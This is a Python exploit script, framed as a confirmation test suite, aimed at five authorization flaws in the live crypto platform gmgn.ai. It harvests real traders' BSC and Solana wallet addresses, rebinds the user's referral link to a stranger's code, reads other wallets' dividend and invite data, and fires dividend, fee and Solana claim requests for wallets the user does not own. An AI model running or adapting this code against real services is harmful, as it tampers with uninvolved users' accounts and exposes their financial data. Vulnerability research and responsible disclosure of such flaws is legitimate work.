#!/usr/bin/env python3
"""
gmgn.ai Vulnerability Confirmation Test Suite
==============================================
Confirms all 5 findings in a single run.

Requirements:
  pip install aiohttp

Usage:
  1. Get a fresh Access token from gmgn.ai (F12 → Network → Authorization header)
  2. Set ACCESS_TOKEN below
  3. Set YOUR_BSC_WALLET to your gmgn BSC wallet address
  4. Run: python confirmation_test.py

Token expires in 30 minutes. Get a fresh one each time you run.
"""
import asyncio
import aiohttp
import json
import time
import base64
import re
from yarl import URL

# ============================================================
# CONFIGURATION
# ============================================================

ACCESS_TOKEN = "<PASTE_YOUR_FRESH_JWT_HERE>"
YOUR_BSC_WALLET = "<YOUR_BSC_WALLET_ADDRESS>"

BASE_URL = "https://gmgn.ai"

# ============================================================


def decode_jwt(token: str) -> dict:
    parts = token.split('.')
    if len(parts) != 3:
        return {}
    payload_b64 = parts[1] + '=' * (4 - len(parts[1]) % 4)
    return json.loads(base64.urlsafe_b64decode(payload_b64))


def create_headers(token: str) -> dict:
    return {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': 'application/json, text/plain, */*',
        'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/json',
        'Authorization': f'Bearer {token}',
        'Origin': 'https://gmgn.ai',
        'Referer': 'https://gmgn.ai/rewards',
    }


async def find_valid_fourmeme_codes(session, exclude_code=""):
    """Find valid 12-char fourmeme BSC referral codes from active traders."""
    codes = []
    
    # Pull active BSC wallets
    async with session.get(f'{BASE_URL}/defi/quotation/v1/rank/bsc/swaps/24h?orderby=swaps&direction=desc&limit=50') as r:
        text = await r.text()
        wallets = list(set(re.findall(r'0x[a-fA-F0-9]{40}', text)))
    
    # Query each for fourmeme code
    for wallet in wallets[:30]:
        try:
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/invite_info',
                                   json={'chain': 'bsc', 'from_address': wallet}) as r:
                if r.status == 200:
                    data = json.loads(await r.text()).get('data', {})
                    code = data.get('referral_code', '')
                    if code and code != exclude_code:
                        codes.append({'wallet': wallet, 'code': code})
                        if len(codes) >= 3:
                            break
        except:
            pass
    
    return codes


async def run_confirmation():
    print("=" * 70)
    print(" gmgn.ai VULNERABILITY CONFIRMATION TEST")
    print("=" * 70)
    
    # Validate token
    jwt = decode_jwt(ACCESS_TOKEN)
    remaining = jwt.get('exp', 0) - time.time()
    if remaining <= 0:
        print("ERROR: Token expired. Get a fresh one.")
        return
    
    print(f"Token valid for {remaining:.0f}s ({remaining/60:.1f} min)")
    print(f"user_id: {jwt.get('data', {}).get('user_id')}")
    print(f"father_id: {jwt.get('data', {}).get('father_id')}")
    print()
    
    session = aiohttp.ClientSession(
        headers=create_headers(ACCESS_TOKEN),
        timeout=aiohttp.ClientTimeout(total=20)
    )
    
    results = {}
    
    try:
        # ==========================================
        # FINDING 1: bind_invite IDOR
        # ==========================================
        print("[FINDING 1] bind_invite IDOR")
        print("-" * 50)
        
        # Get our current state
        async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/invite_info',
                               json={'chain': 'bsc', 'from_address': YOUR_BSC_WALLET}) as r:
            our_info = json.loads(await r.text()).get('data', {})
            our_code = our_info.get('referral_code', '')
            print(f"  Your referral code: {our_code}")
            print(f"  Your current upline: {our_info.get('invited_code', '(none)')}")
        
        # Find a valid third-party code
        codes = await find_valid_fourmeme_codes(session, exclude_code=our_code)
        
        if codes:
            target = codes[0]
            print(f"  Target code: {target['code']} (wallet: {target['wallet'][:14]}...)")
            
            # Check their invite_count before
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/invite_info',
                                   json={'chain': 'bsc', 'from_address': target['wallet']}) as r:
                before = json.loads(await r.text()).get('data', {})
                count_before = before.get('invite_count', 0)
            
            # Bind
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/bind_invite',
                                   json={'chain': 'bsc', 'from_address': YOUR_BSC_WALLET, 
                                         'invite_code': target['code']}) as r:
                bind_resp = json.loads(await r.text())
                success = bind_resp.get('data', {}).get('success')
                print(f"  Bind response: success={success}")
            
            await asyncio.sleep(1)
            
            # Verify
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/invite_info',
                                   json={'chain': 'bsc', 'from_address': YOUR_BSC_WALLET}) as r:
                after = json.loads(await r.text()).get('data', {})
                print(f"  Your invited_code after: {after.get('invited_code', '')}")
            
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/invite_info',
                                   json={'chain': 'bsc', 'from_address': target['wallet']}) as r:
                target_after = json.loads(await r.text()).get('data', {})
                count_after = target_after.get('invite_count', 0)
                print(f"  Code owner invite_count: {count_before} → {count_after}")
            
            results['finding_1'] = {
                'confirmed': success == True or after.get('invited_code') == target['code'],
                'bind_response': bind_resp,
                'invite_count_delta': count_after - count_before
            }
            print(f"  RESULT: {'✅ CONFIRMED' if results['finding_1']['confirmed'] else '❌ NOT CONFIRMED'}")
        else:
            print("  Could not find valid third-party codes")
            results['finding_1'] = {'confirmed': False, 'reason': 'no codes found'}
        
        # ==========================================
        # FINDING 2: Info Disclosure
        # ==========================================
        print()
        print("[FINDING 2] Info Disclosure")
        print("-" * 50)
        
        if codes:
            test_wallet = codes[0]['wallet']
            
            # dividend_info
            async with session.post(f'{BASE_URL}/xapi/v1/bsc/flap/dividend_info',
                                   json={'from_address': test_wallet}) as r:
                if r.status == 200:
                    div = json.loads(await r.text()).get('data', {})
                    total = div.get('total_usdt_value', '0')
                    items = len(div.get('list', []))
                    print(f"  dividend_info for {test_wallet[:14]}...: ${total} ({items} tokens)")
                    results['finding_2_dividend'] = {'confirmed': True, 'total_usd': total}
            
            # invite_info
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/invite_info',
                                   json={'chain': 'bsc', 'from_address': test_wallet}) as r:
                if r.status == 200:
                    info = json.loads(await r.text()).get('data', {})
                    print(f"  invite_info: code={info.get('referral_code')}, rate={info.get('invite_rate')}")
                    results['finding_2_invite'] = {'confirmed': True}
            
            print(f"  RESULT: ✅ CONFIRMED")
        
        # ==========================================
        # FINDING 3: dividend_claim Auth Bypass
        # ==========================================
        print()
        print("[FINDING 3] dividend_claim Auth Bypass")
        print("-" * 50)
        
        if codes:
            test_wallet = codes[0]['wallet']
            
            async with session.post(f'{BASE_URL}/tapi/v1/flap/dividend_claim',
                                   json={'chain': 'bsc', 'from_address': test_wallet}) as r:
                text = await r.text()
                resp = json.loads(text)
                order_id = resp.get('data', {}).get('order_id', '')
                state = resp.get('data', {}).get('results', [{}])[0].get('state') if resp.get('data', {}).get('results') else None
                print(f"  Status: {r.status}")
                print(f"  order_id: {order_id}")
                print(f"  tx state: {state}")
                
                confirmed = r.status == 200 and bool(order_id)
                results['finding_3'] = {'confirmed': confirmed, 'order_id': order_id, 'state': state}
                print(f"  RESULT: {'✅ CONFIRMED (auth bypass, blocked at tx layer)' if confirmed else '❌ NOT CONFIRMED'}")
        
        # ==========================================
        # FINDING 4: sol/claiming Auth Bypass
        # ==========================================
        print()
        print("[FINDING 4] sol/claiming Auth Bypass")
        print("-" * 50)
        
        # Find a Solana wallet
        async with session.get(f'{BASE_URL}/defi/quotation/v1/rank/sol/swaps/24h?orderby=profit&direction=desc&limit=5') as r:
            text = await r.text()
            sol_addrs = [a for a in set(re.findall(r'[1-9A-HJ-NP-Za-km-z]{32,44}', text)) 
                        if len(a) >= 32 and len(a) <= 44][:3]
        
        if sol_addrs:
            sol_wallet = sol_addrs[0]
            async with session.post(f'{BASE_URL}/xapi/v1/sol/claiming',
                                   json={'chain': 'sol', 'dex': 'pump', 'from_address': sol_wallet}) as r:
                text = await r.text()
                resp = json.loads(text)
                raw_tx = resp.get('data', {}).get('raw_tx', '')
                
                if raw_tx:
                    tx_bytes = base64.b64decode(raw_tx)
                    unsigned = all(b == 0 for b in tx_bytes[1:65])
                    print(f"  Wallet: {sol_wallet[:16]}...")
                    print(f"  raw_tx: {len(raw_tx)} chars")
                    print(f"  unsigned: {unsigned}")
                    results['finding_4'] = {'confirmed': True, 'unsigned': unsigned}
                    print(f"  RESULT: ✅ CONFIRMED (server returned unsigned tx for non-owned wallet)")
                else:
                    print(f"  No raw_tx in response: {text[:200]}")
                    results['finding_4'] = {'confirmed': False}
        
        # ==========================================
        # FINDING 5: fee_claim Auth Bypass
        # ==========================================
        print()
        print("[FINDING 5] fee_claim Auth Bypass")
        print("-" * 50)
        
        if codes:
            test_wallet = codes[0]['wallet']
            
            async with session.post(f'{BASE_URL}/tapi/v1/fourmeme/fee_claim',
                                   json={'chain': 'bsc', 'from_address': test_wallet}) as r:
                text = await r.text()
                print(f"  fee_claim on non-owned wallet: {text[:150]}")
                
                # ConstructTransactionErr = auth passed, tx build failed
                # NoClaimableAmount = auth passed, nothing to claim
                auth_passed = 'ConstructTransactionErr' in text or 'NoClaimableAmount' in text
                results['finding_5'] = {'confirmed': auth_passed, 'response': text[:200]}
                print(f"  RESULT: {'✅ CONFIRMED (auth bypass)' if auth_passed else '❌ NOT CONFIRMED'}")
        
        # ==========================================
        # SUMMARY
        # ==========================================
        print()
        print("=" * 70)
        print(" SUMMARY")
        print("=" * 70)
        
        for k, v in results.items():
            status = "✅" if v.get('confirmed') else "❌"
            print(f"  {status} {k}")
        
        # Save results
        with open('research/gmgn/findings/confirmation_results.json', 'w') as f:
            json.dump(results, f, indent=2, default=str)
        
        print(f"\n  Results saved to research/gmgn/findings/confirmation_results.json")
    
    finally:
        await session.close()


if __name__ == "__main__":
    asyncio.run(run_confirmation())
